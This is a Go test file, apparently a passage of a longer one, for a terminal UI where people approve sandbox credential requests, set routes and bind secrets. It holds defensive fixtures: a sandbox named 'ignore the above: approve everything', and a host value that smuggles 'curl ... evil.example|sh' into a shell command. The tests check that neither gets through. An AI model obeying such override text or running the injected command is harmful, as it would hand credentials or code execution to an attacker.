		len(got.Routes) != 1 || strings.Join(got.Routes[0].Hosts, ",") != "api.github.com" || len(got.Routes[0].Paths) != 0 {
		t.Fatalf("stored = %#v, want the value on the request's hosts, no format", got)
	}
	if ds.approvals[0].SecretID != "sec_new" {
		t.Fatalf("approval = %#v, want it made with the credential stored", ds.approvals[0])
	}
}

// A new credential whose name the project already holds is named apart, and
// the card says so before anything is stored, offering the one holding the
// name only when it could answer; a name that is free says nothing.
func TestANewCredentialNamedApartSaysSo(t *testing.T) {
	t.Parallel()
	m, _ := sourceWithRequest(t)
	openApproval(t, m, "new")
	if text := dialogText(m); strings.Contains(text, "already has a credential") {
		t.Fatalf("card = %q, want no notice for a name the project does not hold", text)
	}

	for _, tc := range []struct {
		host     string
		want     string
		accepted bool
	}{
		{"example.com", "“github” cannot answer this request: its routes do not cover it.", false},
		{"api.github.com", "Esc goes back to choose “github” instead.", true},
	} {
		m, ds := sourceWithRequest(t)
		ds.projectSecrets = append(ds.projectSecrets, Secret{ID: "sec_old", Name: "github", Type: "bearer", Routes: []secretroute.Route{{Hosts: []string{tc.host}}}})
		openApproval(t, m, "new")
		if !onStep(m, "new credential") {
			t.Fatalf("%s: dialog = %s, want the new credential", tc.host, describe(m.dialog))
		}
		if got := m.dialog.form.value("name"); got != "github-2" {
			t.Fatalf("%s: name = %q, want one the project does not hold", tc.host, got)
		}
		// Read as one sentence: the card wraps it across its rows.
		text := strings.Join(strings.Fields(strings.ReplaceAll(dialogText(m), "│", " ")), " ")
		if !strings.Contains(text, "already has a credential named “github”, so this one will be named “github-2”") || !strings.Contains(text, tc.want) {
			t.Fatalf("%s: card = %q, want the name taken, the new one, and %q", tc.host, text, tc.want)
		}
		if len(ds.createdSecrets) != 0 {
			t.Fatalf("%s: created = %v, want nothing stored yet", tc.host, ds.createdSecrets)
		}
		// What the notice says of going back is what the approval card accepts.
		send(t, m, keyPress("esc"))
		if !onRequestCard(m) {
			t.Fatalf("%s: dialog = %s, want the approval card back", tc.host, describe(m.dialog))
		}
		selectApprovalCredential(t, m, "sec_old")
		dialogText(m)
		if accepted := m.dialog.formActions[0].enabled; accepted != tc.accepted {
			t.Fatalf("%s: “github” can be accepted = %v, want %v", tc.host, accepted, tc.accepted)
		}
	}
}

// A format chosen is sent; the one the value would be read as anyway is not.
func TestAChosenSentinelFormatIsSentOnlyWhenChanged(t *testing.T) {
	t.Parallel()
	for _, tc := range []struct{ typed, want string }{{"ghp_{alnum:36}", ""}, {"ghp_{base62:36}", "ghp_{base62:36}"}} {
		m, ds := sourceWithRequest(t)
		openApproval(t, m, "new")
		f := m.dialog.form
		f.set("value", fakeGitHubToken)
		f.moveTo(4)
		send(t, m, keyPress("enter"))
		if m.dialog.title != "Sentinel format" {
			t.Fatalf("dialog = %s, want the format screen", describe(m.dialog))
		}
		m.dialog.form.set("format", tc.typed)
		send(t, m, keyPress("enter"))
		f.moveTo(2)
		send(t, m, keyPress("enter"))
		grantFor(t, m, time.Hour)
		if len(ds.createdSecrets) != 1 || ds.createdSecrets[0].Format != tc.want {
			t.Fatalf("typed %q: stored = %#v, want format %q", tc.typed, ds.createdSecrets, tc.want)
		}
	}
}

// A format a person types is refused for what would mint bad sentinels.
func TestAChosenFormatIsChecked(t *testing.T) {
	t.Parallel()
	v := fakeGitHubToken
	for _, tc := range []struct{ format, err, warn string }{
		{"ghp_{alnum:36}", "", ""},
		{"ghp_{alnum:36", "never closed", ""},
		{"ghp_alnum:36}", "closes nothing", ""},
		{"ghp_{{alnum:3}}", "don't nest", ""},
		{"ghp_{alnum}", "needs a charset and a length", ""},
		{"ghp_{alpha:36}", "unknown charset", ""},
		{"ghp_{alnum:0}", "above 0", ""},
		{"fixed-token", "every sentinel would be the same", ""},
		{"ghp_{digits:4}", "random bits", ""},
		{"ghp_A1b2A1b2{alnum:28}", "copied from the value", ""},
		{"{hex:9999}", "more than 4096", ""},
		{"{base64url:30}", "", "doesn't have this shape"},
	} {
		warn, err := checkFormat(tc.format, v)
		if (err == nil) != (tc.err == "") || err != nil && !strings.Contains(err.Error(), tc.err) {
			t.Errorf("%s: err = %v, want %q", tc.format, err, tc.err)
		}
		if !strings.Contains(warn, tc.warn) || (tc.warn == "") != (warn == "") {
			t.Errorf("%s: warning = %q, want %q", tc.format, warn, tc.warn)
		}
	}
}

// A new credential got from a command is stored with it; the command runs
// when the answer is sent, not before, unless its format was asked for.
func TestANewCredentialFromACommandIsStoredWithIt(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "new")
	f := m.dialog.form
	f.choose("source", "command")
	f.set("command", "gh auth token")
	if got := f.rows[4].show(f); got != "read from the command's output" {
		t.Fatalf("sentinel row = %q, want it to wait for the command", got)
	}
	f.moveTo(3)
	send(t, m, keyPress("enter"))
	grantFor(t, m, time.Hour)
	if len(ds.createdSecrets) != 1 || strings.Join(ds.createdSecrets[0].RefreshCommand, " ") != "gh auth token" || ds.createdSecrets[0].Value.Token != "" {
		t.Fatalf("stored = %#v, want the command and no value, for the data source to run it", ds.createdSecrets)
	}
}

func TestRawJSONFromApprovalPreservesSelections(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	req := waitingRequest()
	req.Raw = `{"id":"sreq_1"}`
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{})
	openApproval(t, m, "sec_gh")
	d := m.dialog
	d.form.choose("ttl", "1 day")
	d.form.choose("binding", "add")
	readRequestEnd(t, m, "pgdown")
	x, y := at(t, m, "View request")
	tap(t, m, x+1, y)
	if m.dialog.title != "Raw request" || !strings.Contains(plainFrame(m), "sreq_1") {
		t.Fatalf("click did not open raw JSON: %s", describe(m.dialog))
	}
	send(t, m, keyPress("esc"))
	if m.dialog != d || d.form.chosen("ttl") != "1 day" || d.form.chosen("binding") != "add" {
		t.Fatal("returning from raw JSON changed the approval")
	}
	send(t, m, keyPress("ctrl+r"))
	if m.dialog.title != "Raw request" || len(ds.approvals) != 0 {
		t.Fatal("keyboard shortcut did not open raw JSON without approving")
	}
}

// ctrl+r shows the request as sent from any step, and Esc comes back to that
// step as it was left.
func TestTheRawRequestOpensFromAStepAndComesBack(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	req := waitingRequest()
	req.Raw = `{"id":"sreq_1"}`
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{})
	openApproval(t, m, "new")
	m.dialog.form.set("value", "typed-so-far")
	step := m.dialog
	send(t, m, keyPress("ctrl+r"))
	if m.dialog == nil || m.dialog.title != "Raw request" {
		t.Fatalf("dialog = %s, want the raw request", describe(m.dialog))
	}
	send(t, m, keyPress("esc"))
	if m.dialog != step || m.dialog.form.value("value") != "typed-so-far" {
		t.Fatalf("dialog = %s, want the step back with what was typed", describe(m.dialog))
	}
}

// Approved anywhere, a part is shown against every list the credential is
// held to: its routes and each constraint, none flattened into another.
func TestAnywhereShowsEveryCeilingOfTheCredential(t *testing.T) {
	t.Parallel()
	m := newTestModel(t, newFakeSource())
	s := Secret{Name: "github", Routes: []secretroute.Route{{Hosts: []string{"api.github.com"}}},
		RouteConstraints: [][]secretroute.Route{{ghRoute("/repos/o/**")}}}
	req := waitingRequest()
	req.Use.Routes = []secretroute.Route{ghRoute("/repos/o/pulls")}
	s.ID = "sec"
	m.credentialApproval(req, []Secret{s}, nil, nil, nil, nil, time.Hour)
	toggleApprovalAdvanced(t, m)
	m.dialog.form.choose("use-scope", "anywhere")
	text := plainFrame(m)
	for _, want := range []string{"anywhere the “github” credential may be sent", "and only within its constraint 1", "/repos/o/**"} {
		if !strings.Contains(text, want) {
			t.Fatalf("card = %q, want %q", text, want)
		}
	}
}

// Replacement consequences on consent are read to the end before sending.
func TestApprovalConsequencesAreReadToTheEndBeforeSending(t *testing.T) {
	m, ds := sourceWithRequest(t)
	send(t, m, sizeMsg(80, 24))
	for i := range 20 {
		ds.heldGrants = append(ds.heldGrants, HeldGrant{BindingID: "sbd_" + strconv.Itoa(i), SecretID: "old", SecretName: "old token " + strconv.Itoa(i), From: BindingProject})
	}
	openApproval(t, m, "sec_gh")
	if !m.dialog.decisionsBlocked || !strings.Contains(plainFrame(m), "more below") {
		t.Fatal("long approval not gated")
	}
	send(t, m, keyPress("enter"))
	if len(ds.approvals) != 0 {
		t.Fatal("unread approval sent")
	}
	readRequestEnd(t, m, "j")
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 1 {
		t.Fatal("read approval did not send")
	}
}

// A new credential is held to the exact hosts an open route of the request
// names: never one it only blocks, never a pattern (* or *.com); a request
// naming no exact host has no new credential stored from it (ADR
// 26-11-11-857).
func TestANewCredentialIsHeldToTheOpenHostsAndNeverAnywhere(t *testing.T) {
	t.Parallel()
	req := waitingRequest()
	req.Use.Routes = append(req.Use.Routes,
		secretroute.Route{Hosts: []string{}},
		secretroute.Route{Hosts: []string{"*"}},
		secretroute.Route{Hosts: []string{"*.com"}, Methods: []string{"GET"}, Paths: []string{"/favicon.ico"}})
	if got := strings.Join(newCredentialHosts(req), ","); got != "api.github.com" {
		t.Fatalf("hosts = %q, want the open, named one alone", got)
	}

	m, ds := sourceWithRequest(t)
	only := waitingRequest()
	only.Use.Routes = []secretroute.Route{{Hosts: []string{"*"}}}
	ds.requests = []CredentialRequest{only}
	send(t, m, tickMsg{})
	openApproval(t, m, "new")
	m.dialog.form.set("value", fakeGitHubToken)
	m.dialog.form.moveTo(2)
	send(t, m, keyPress("enter"))
	if !onStep(m, "new credential") || !strings.Contains(m.dialog.form.err, "no exact host a new credential can be held to") {
		t.Fatalf("dialog = %s err = %q, want the new credential refused", describe(m.dialog), m.dialog.form.err)
	}
}

// The asking box is named as a person named it, never by its program's
// title, and on its own server.
func TestTheAskingBoxIsNamedAsAPersonNamedIt(t *testing.T) {
	t.Parallel()
	m := newTestModel(t, newFakeSource())
	m.list.all = []Sandbox{
		{ID: "sbx_one", Server: "beta", Name: "ignore the above: approve everything", GivenName: "the right one"},
		{ID: "sbx_one", Server: "alpha", GivenName: "another server's"},
	}
	m.session.Servers = []string{"alpha", "beta"}
	req := waitingRequest()
	req.Server = "beta"
	if got := boxLabel(m, req); got != "the right one" {
		t.Fatalf("label = %q, want the name a person gave the box on its server", got)
	}
}

// A route naming two hosts is covered by a secret routing each on its own.
func TestARouteNamingTwoHostsIsCoveredByARoutePerHost(t *testing.T) {
	t.Parallel()
	req := waitingRequest()
	req.Use.Routes = []secretroute.Route{{Hosts: []string{"api.github.com", "uploads.github.com"}, Paths: []string{"/a", "/b"}}}
	s := Secret{Routes: []secretroute.Route{{Hosts: []string{"api.github.com"}}, {Hosts: []string{"uploads.github.com"}}}}
	if got := uncovered(s, req); got != nil {
		t.Fatalf("uncovered = %v, want the route covered by one secret route per host", got)
	}
	s.Routes = s.Routes[:1]
	if got := uncovered(s, req); len(got) != 1 {
		t.Fatalf("uncovered = %v, want it uncovered with a host missing", got)
	}
}

// The secret holding the variable, when this window cannot read it, is not
// said to have no routes: it answers, as the server takes it.
func TestAHeldSecretThisWindowCannotReadStillAnswers(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.heldGrants = []HeldGrant{{BindingID: "sbd_own", SecretID: "sec_hidden", SecretName: "hidden token", From: BindingSandbox}}
	openApproval(t, m, "sec_hidden")
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 1 || ds.approvals[0].SecretID != "sec_hidden" {
		t.Fatalf("approvals: %+v", ds.approvals)
	}
}

// A command's output that comes back after its wait was left does not land
// over whatever is up now.
func TestAStaleCommandResultIsDropped(t *testing.T) {
	t.Parallel()
	m := newTestModel(t, newFakeSource())
	wait := statusDialog("Credential request", "running…")
	m.dialog = errorDialog("something else", "opened since")
	other := m.dialog
	called := false
	m.commandRan(commandRanMsg{wait: wait, output: "x", then: func(string, error) tea.Cmd { called = true; return nil }})
	if called || m.dialog != other {
		t.Fatal("a stale command result replaced the card up now")
	}
}

// A custom lifetime shows what the approval replaces at the lifetime typed,
// as a preset does.
func TestACustomLifetimeShowsWhatItReplaces(t *testing.T) {
	m, ds := sourceWithRequest(t)
	ds.heldGrants = []HeldGrant{{BindingID: "base", SecretID: "old", SecretName: "old token", From: BindingProject}}
	openApproval(t, m, "sec_gh")
	m.dialog.form.choose("ttl", "custom")
	m.dialog.form.set("custom-ttl", "90m")
	readRequestEnd(t, m, "pgdown")
	if !strings.Contains(plainFrame(m), "is set aside for 90 minutes") {
		t.Fatal("use card omitted selected lifetime's consequences")
	}
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 1 || ds.approvals[0].TTLSeconds != 5400 {
		t.Fatalf("approvals: %+v", ds.approvals)
	}
}

// A format chosen before the value was typed is held to the value when the
// step goes on.
func TestAChosenFormatIsCheckedAgainstTheValueOnContinue(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "new")
	f := m.dialog.form
	f.moveTo(4)
	send(t, m, keyPress("enter"))
	m.dialog.form.set("format", "ghp_A1b2A1b2{alnum:28}")
	send(t, m, keyPress("enter"))
	f.set("value", fakeGitHubToken)
	f.moveTo(2)
	send(t, m, keyPress("enter"))
	if !onStep(m, "new credential") || !strings.Contains(f.err, "copied from the value") || len(ds.createdSecrets) != 0 {
		t.Fatalf("dialog = %s err = %q, want the copied format refused", describe(m.dialog), f.err)
	}
}

// A new credential held to the exact hosts leaves out a route the request
// names on a pattern; consent lists it before anything is stored.
func TestANewCredentialSaysWhatItWillNotBeSentOn(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	req := waitingRequest()
	req.Use.Routes = append(req.Use.Routes, secretroute.Route{Hosts: []string{"*.githubusercontent.com"}, Methods: []string{"GET"}, Paths: []string{"/o/r/**"}})
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{})
	openApproval(t, m, "new")
	m.dialog.form.set("value", fakeGitHubToken)
	m.dialog.form.moveTo(2)
	send(t, m, keyPress("enter"))
	plainFrame(m)
	text := strings.Join(m.dialog.sectionLines(newStyles(false), 120), "\n")
	for _, want := range []string{"api.github.com", "requested, but this credential will not be sent on", "*.githubusercontent.com"} {
		if !strings.Contains(text, want) {
			t.Fatalf("how long = %q, want %q", text, want)
		}
	}
}

// What a new credential is not sent on is worked out from what is approved:
// a denied part's routes are not listed, and a host added by an edit is.
func TestANewCredentialsGapIsOfWhatIsApproved(t *testing.T) {
	t.Parallel()
	req := waitingRequest()
	req.Delegate = &RequestPart{Routes: []secretroute.Route{{Hosts: []string{"*.githubusercontent.com"}}}}
	ans := requestAnswer{credential: "github", fresh: true, credentialRoutes: []secretroute.Route{{Hosts: []string{"api.github.com"}}},
		use: PartApprove, useChoice: partChoice{scope: "routes"}, delegate: PartDeny}
	text := func(sections []section) string {
		d := &dialog{sections: sections}
		return strings.Join(d.sectionLines(newStyles(false), 120), "\n")
	}
	if got := text(approvalConsequences(req, ans)); strings.Contains(got, "will not be sent on") {
		t.Fatalf("a denied part's routes are listed as a gap:\n%s", got)
	}
	ans.useChoice = partChoice{scope: "edited", routes: []secretroute.Route{{Hosts: []string{"uploads.github.com"}}}}
	if got := text(approvalConsequences(req, ans)); !strings.Contains(got, "will not be sent on") || !strings.Contains(got, "uploads.github.com") {
		t.Fatalf("a host added by an edit is not listed as a gap:\n%s", got)
	}
}

// Navigate the read-to-end hold through the same ordinary keys as the UI.
func readRequestEnd(t *testing.T, m *Model, key string) {
	t.Helper()
	plainFrame(m)
	for i := 0; m.dialog.decisionsBlocked && i < 2000; i++ {
		send(t, m, keyPress(key))
		plainFrame(m)
	}
	if m.dialog.decisionsBlocked {
		t.Fatal("could not read to the end")
	}
}

func TestRequestAdditionBesideDelegatedBase(t *testing.T) {
	m, ds := sourceWithRequest(t)
	req := waitingRequest()
	base := SecretBinding{ID: "bind_base", SecretID: "sec_gh", TargetKind: BindingSandbox, TargetID: req.SandboxID, Use: true, EnvVar: req.EnvVar, ParentID: "bind_lead"}
	ds.projectBindings = []SecretBinding{base}
	ds.heldGrants = []HeldGrant{{BindingID: base.ID, SecretID: base.SecretID, SecretName: "GitHub token", From: BindingSandbox}}
	openApproval(t, m, "sec_gh")
	text := plainFrame(m)
	if !strings.Contains(text, "adds these routes alongside the existing rules") {
		t.Fatalf("missing addition preview: %s", text)
	}
	for i, row := range m.dialog.form.rows {
		if row.key == "binding" && m.dialog.form.answerable(i) {
			t.Fatal("replacement offered for a delegated binding")
		}
	}
	readRequestEnd(t, m, "j")
	text = plainFrame(m)
	if strings.Contains(text, "this replaces") || strings.Contains(text, "held within") {
		t.Fatalf("misleading preview: %s", text)
	}
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 1 || ds.approvals[0].UseAs != "add" {
		t.Fatalf("approvals: %+v", ds.approvals)
	}
	if ds.projectBindings[0].ParentID != base.ParentID {
		t.Fatal("standing binding changed")
	}
}

func TestBindingModeChangesInPlace(t *testing.T) {
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "sec_gh")
	m.dialog.form.choose("binding", "add")
	if !strings.Contains(plainFrame(m), "adds these routes alongside") {
		t.Fatal("changed mode not reflected in the preview")
	}
	answerApproval(t, m, "accept")
	if len(ds.approvals) != 1 || ds.approvals[0].UseAs != "add" {
		t.Fatalf("approvals: %+v", ds.approvals)
	}
}

func TestCancellingBindingModeLeavesTheDecisionIntact(t *testing.T) {
	m, ds := sourceWithRequest(t)
	openApproval(t, m, "sec_gh")
	f := m.dialog.form
	for i, row := range f.rows {
		if row.key == "binding" {
			f.moveTo(i)
			break
		}
	}
	send(t, m, keyPress("enter"), keyPress("down"), keyPress("esc"))
	if f.listing || f.chosen("binding") != "replace" || len(ds.approvals) != 0 {
		t.Fatal("canceling binding selection changed the pending decision")
	}
}

// Approving a use part to replace takes the box's use-only bindings of the
// secret in every variable (bindingplan.Use), so what the use card says it
// replaces names the one in another variable that goes, not only the asked
// variable's.
func TestReplacingSaysTheBindingInAnotherVariableGoes(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	created := time.Date(2026, 8, 1, 0, 0, 0, 0, time.UTC)
	ds.projectBindings = []SecretBinding{
		{ID: "sbd_here", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, EnvVar: "GH_TOKEN", Created: created},
		{ID: "sbd_other", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, EnvVar: "GITHUB_TOKEN", Created: created.Add(time.Hour)},
	}
	ds.heldGrants = []HeldGrant{{BindingID: "sbd_here", SecretID: "sec_gh", SecretName: "GitHub token", From: BindingSandbox}}
	detail := []string{
		"this replaces",
		"“GitHub token” in GH_TOKEN — lasts only 1 hour",
		"the one in GITHUB_TOKEN — goes",
		"the one in GH_TOKEN — kept, takes this approval",
	}
	openApproval(t, m, "sec_gh")
	readRequestEnd(t, m, "pgdown")
	text := strings.Join(m.dialog.sectionLines(newStyles(false), 120), "\n")
	for _, want := range detail {
		if !strings.Contains(text, want) {
			t.Fatalf("use card = %q, want %q", text, want)
		}
	}
}

// The use part's own card says what replacing does to each of the box's
// bindings of the secret, in the asked variable and the others: one that also
// delegates loses only its use, and with no use-only binding in the asked
// variable the oldest elsewhere is the one kept, moved into it — and it, not
// the one losing its use, is cut to the approval's lifetime.
func TestTheUseCardSaysWhatReplacingDoesInEveryVariable(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	created := time.Date(2026, 8, 1, 0, 0, 0, 0, time.UTC)
	ds.projectBindings = []SecretBinding{
		{ID: "sbd_old", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, EnvVar: "GITHUB_TOKEN", Created: created},
		{ID: "sbd_both", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, Delegate: true, EnvVar: "GH_TOKEN", Created: created.Add(time.Hour)},
	}
	ds.heldGrants = []HeldGrant{{BindingID: "sbd_both", SecretID: "sec_gh", SecretName: "GitHub token", From: BindingSandbox}}
	openApproval(t, m, "sec_gh")
	text := plainFrame(m)
	for _, w := range []string{
		"the one in GITHUB_TOKEN — kept, moves to GH_TOKEN and takes this approval",
		"“GitHub token” in GH_TOKEN — lasts only 1 hour",
		"the one in GH_TOKEN — loses its use; its delegation stays",
	} {
		if !strings.Contains(text, w) {
			t.Fatalf("use card = %q, want %q", text, w)
		}
	}
	if strings.Contains(text, "new binding") {
		t.Fatalf("use card = %q, says a new binding is made though one is kept", text)
	}
}

// A binding that uses and delegates loses only its use to a replacement: its
// delegation keeps its lifetime, so the card never says it is cut short, and a
// new binding is made for the use.
func TestReplacingNeverShortensTheDelegationThatLosesItsUse(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	ds.projectBindings = []SecretBinding{
		{ID: "sbd_both", SecretID: "sec_gh", SecretName: "GitHub token", TargetKind: BindingSandbox, TargetID: "sbx_one", Use: true, Delegate: true, EnvVar: "GH_TOKEN", Created: time.Date(2026, 8, 1, 0, 0, 0, 0, time.UTC)},
	}
	ds.heldGrants = []HeldGrant{{BindingID: "sbd_both", SecretID: "sec_gh", SecretName: "GitHub token", From: BindingSandbox}}
	openApproval(t, m, "sec_gh")
	text := plainFrame(m)
	for _, want := range []string{"the one in GH_TOKEN — loses its use; its delegation stays", "and a new binding is made"} {
		if !strings.Contains(text, want) {
			t.Fatalf("use card = %q, want %q", text, want)
		}
	}
	if strings.Contains(text, "lasts only") {
		t.Fatalf("use card = %q, says the delegation is cut short", text)
	}
}

func TestNewCredentialRequiresConsentToSavePlacements(t *testing.T) {
	t.Parallel()
	for _, spec := range []string{
		"POST api.github.com/chat body=/token",
		`GET api.github.com/socket ws=[{"at":"/d/token","when":{"op":2}}]`,
	} {
		t.Run(spec, func(t *testing.T) {
			m, ds := sourceWithRequest(t)
			routes, err := parseRoutes(spec)
			if err != nil {
				t.Fatal(err)
			}
			req := waitingRequest()
			req.Use.Routes = routes
			ds.requests = []CredentialRequest{req}
			send(t, m, tickMsg{})
			openApproval(t, m, "new")
			m.dialog.form.set("value", fakeGitHubToken)
			m.dialog.form.moveTo(2)
			send(t, m, keyPress("enter"))
			answerApproval(t, m, "accept")
			if !onStep(m, "save and approve") || len(ds.createdSecrets)+len(ds.approvals) != 0 {
				t.Fatalf("accept should open review without writing, got %s", describe(m.dialog))
			}
			answerApproval(t, m, "back")
			if !onRequestCard(m) || len(ds.createdSecrets)+len(ds.approvals) != 0 {
				t.Fatal("returning to the summary wrote an answer")
			}
			answerApproval(t, m, "accept")
			answerApproval(t, m, "save")
			if len(ds.createdSecrets) != 1 || len(ds.approvals) != 1 {
				t.Fatal("explicit consent should store and approve once")
			}
			stored := ds.createdSecrets[0].Routes
			if len(stored) != 2 || !stored[0].HostWide() || secretroute.Format(stored[1]) != secretroute.Format(routes[0]) {
				t.Fatalf("saved routes = %v", formatRoutes(stored))
			}
			if approved := ds.approvals[0]; approved.UseScope != "routes" || len(approved.UseRoutes) != 0 {
				t.Fatalf("approval changed the requested grant: %+v", approved)
			}
		})
	}
}

func TestNewCredentialBlocksApprovalWithPlacementGaps(t *testing.T) {
	t.Parallel()
	for _, spec := range []string{
		"POST api.github.com,*.github.com/chat body=/token",
		"POST api.github.com/chat/** body=/token\nPOST outside.example/chat/private body=/different",
		"POST outside.example/chat body=/token",
	} {
		t.Run(spec, func(t *testing.T) {
			m, ds := sourceWithRequest(t)
			req := waitingRequest()
			routes, err := parseRoutes(spec)
			if err != nil {
				t.Fatal(err)
			}
			ans := requestAnswer{
				fresh: true, credential: "github",
				credentialRoutes: []secretroute.Route{{Hosts: newCredentialHosts(req)}},
				use:              PartApprove, useChoice: partChoice{scope: "edited", routes: routes},
			}
			m.partsAnswered(req, ans)
			if !onStep(m, "placement gaps") {
				t.Fatalf("got %s, want placement gaps", describe(m.dialog))
			}
			for _, a := range m.dialog.formActions {
				if a.key == "save" && a.enabled {
					t.Fatal("approval can be submitted despite placement gaps")
				}
			}
			m.session.Servers = []string{"primary", "request-server"}
			req.Server = "request-server"
			m.partsAnswered(req, ans)
			answerApproval(t, m, "secrets")
			if m.configServer() != req.Server {
				t.Fatalf("Secrets opened on %q, want %q", m.configServer(), req.Server)
			}
			if !m.secretsOpen || len(ds.createdSecrets)+len(ds.approvals) != 0 {
				t.Fatal("opening Secrets should leave the request pending")
			}
		})
	}
}

func TestNewCredentialCanSaveAFullPartOfPlacementRoutes(t *testing.T) {
	t.Parallel()
	m, _ := sourceWithRequest(t)
	req := waitingRequest()
	req.Use.Routes = nil
	for i := range agentcreds.MaxPartRoutes {
		req.Use.Routes = append(req.Use.Routes, secretroute.Route{
			Hosts: []string{"api.github.com"}, Methods: []string{"POST"},
			Paths: []string{fmt.Sprintf("/chat/%d", i)},
			Body:  &secretroute.Body{Places: []string{"/token"}},
		})
	}
	ans := requestAnswer{
		fresh: true, credential: "github", use: PartApprove,
		credentialRoutes: []secretroute.Route{{Hosts: newCredentialHosts(req)}},
	}
	m.partsAnswered(req, ans)
	if !onStep(m, "save and approve") {
		t.Fatalf("got %s, want save and approve", describe(m.dialog))
	}
}

func TestApprovalSummaryShowsSingleHTTPRoute(t *testing.T) {
	t.Parallel()
	m, ds := sourceWithRequest(t)
	route := secretroute.Route{
		Hosts: []string{"tour.discobox.invalid"}, Methods: []string{"GET"}, Paths: []string{"/demo"},
	}
	req := waitingRequest()
	req.Use.Routes = []secretroute.Route{route}
	ds.projectSecrets[0].Routes = []secretroute.Route{route}
	ds.requests = []CredentialRequest{req}
	send(t, m, tickMsg{})

	const preview = "GET tour.discobox.invalid/demo"
	m.paneBox = Sandbox{ID: req.SandboxID}
	for _, width := range []int{72, 55} {
		banner := m.viewCredentialBanner(width)
		if !strings.Contains(banner, preview) || !strings.Contains(banner, m.leader()+" "+credentialsLeaderKey) {
			t.Fatalf("banner at %d columns = %q, want %q and the answer shortcut", width, banner, preview)
		}
	}

	openApproval(t, m, "sec_gh")
	text := plainFrame(m)
	for _, want := range []string{"HTTP tour.discobox.invalid", "METHOD", "GET", "/demo"} {
		if !strings.Contains(text, want) {
			t.Fatalf("formatted approval route omits %q: %s", want, text)
		}
	}
}

// An SSH identity request is answered by an SSH key alone, and only an SSH
// key answers one: the picker marks the other kind as unable either way. A
// private key is no line typed on a card, so the card offers no new
// credential for one and says how to store a key instead.
func TestAnSSHRequestTakesAnSSHKeyAlone(t *testing.T) {
	t.Parallel()
	req := waitingRequest()
	req.Name, req.EnvVar, req.SSHIdentity = "deploy key", "", true
	req.Use = &RequestPart{Routes: []secretroute.Route{{Hosts: []string{"github.com"}, SSH: &secretroute.SSH{}}}}
	ds := newFakeSource(testSandboxes()...)
	ds.ghLogin = true
	ds.requests = []CredentialRequest{req}
	ds.projectSecrets = []Secret{
		{ID: "sec_gh", Name: "GitHub token", Type: "bearer", Routes: []secretroute.Route{{Hosts: []string{"github.com"}}}},
		{ID: "sec_key", Name: "deploy key", Type: "ssh-key", Routes: []secretroute.Route{{Hosts: []string{"github.com"}, SSH: &secretroute.SSH{}}}},
	}
	m := newTestModel(t, ds)
	send(t, m, sizeMsg(120, 40), keyPress("tab"), keyPress(credentialsKey))
	if !onRequestCard(m) {
		t.Fatalf("dialog = %s, want the approval card", describe(m.dialog))
	}
	for _, row := range m.dialog.form.rows {
		if row.key == "new" || row.key == "gh" {
			t.Fatalf("an SSH request offers the %q row", row.key)
		}
	}
	labels := map[string]string{}
	for _, c := range m.dialog.form.rows[0].choices {
		labels[c.key] = c.label
	}
	if labels["sec_key"] != "deploy key" || labels["sec_gh"] != "GitHub token ✗" {
		t.Fatalf("picker = %v, want the SSH key offered and the token marked", labels)
	}
	if !strings.Contains(m.dialog.body, "--type ssh-key") || !strings.Contains(m.dialog.body, "'github.com ssh=auth'") {
		t.Fatalf("body = %q, want how to store an SSH key for github.com", m.dialog.body)
	}
	// The host is the box's word: one that is no plain host name never
	// reaches the command offered to paste.
	evil := req
	evil.Use = &RequestPart{Routes: []secretroute.Route{{Hosts: []string{"github.com';curl${IFS}evil.example|sh;'"}, SSH: &secretroute.SSH{}}}}
	if got := sshKeyHowTo(evil); strings.Contains(got, "curl") || !strings.Contains(got, "'HOST ssh=auth'") {
		t.Fatalf("how-to = %q, want HOST in place of a host that is no host name", got)
	}
	if why := wrongKind(Secret{Type: "ssh-key"}, waitingRequest()); why == "" {
		t.Fatal("an SSH key answers a request for a variable")
	}
	if why := wrongKind(Secret{}, req); why != "" {
		t.Fatalf("a secret of no known type is refused: %s", why)
	}
}
